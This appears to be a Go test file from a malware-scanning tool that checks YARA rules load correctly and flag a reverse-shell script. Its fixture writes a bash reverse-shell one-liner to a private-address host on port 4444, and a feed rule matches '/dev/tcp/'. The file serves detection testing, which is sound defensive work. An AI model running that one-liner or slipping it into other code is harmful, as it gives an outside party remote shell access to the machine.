//go:build yara

package scan

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/philonitor/philonitor/internal/intel"
)

func TestYara(t *testing.T) {
	dir := t.TempDir()
	shell := filepath.Join(dir, "x.sh")
	os.WriteFile(shell, []byte("#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"), 0o755)
	y, err := LoadYara([]string{"../../rules/yara"}, []intel.YaraRule{
		{Name: "feed", Source: "otx", Text: `rule feed_rule { strings: $a = "/dev/tcp/" condition: $a and filename == "x.sh" }`},
		{Name: "broken", Source: "otx", Text: `rule broken { condition: nope }`},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer y.Close()
	if len(y.Skipped()) != 1 || y.Count() < 10 {
		t.Fatalf("count=%d skipped=%v", y.Count(), y.Skipped())
	}
	s := New(Config{Yara: y})
	r := s.ScanPath(shell)
	names := map[string]bool{}
	for _, m := range r.Yara {
		names[m.Rule] = true
	}
	if !names["PHILO_Reverse_Shell_Script"] || !names["feed_rule"] {
		t.Fatalf("matches: %+v", r.Yara)
	}
	al := Findings(r)
	if len(al) != 1 || al[0].Finding.Severity.String() != "HIGH" {
		t.Errorf("findings: %+v", al)
	}
	if r := s.ScanPath("/usr/bin/ls"); len(r.Yara) != 0 {
		t.Errorf("false positive on ls: %+v", r.Yara)
	}
}
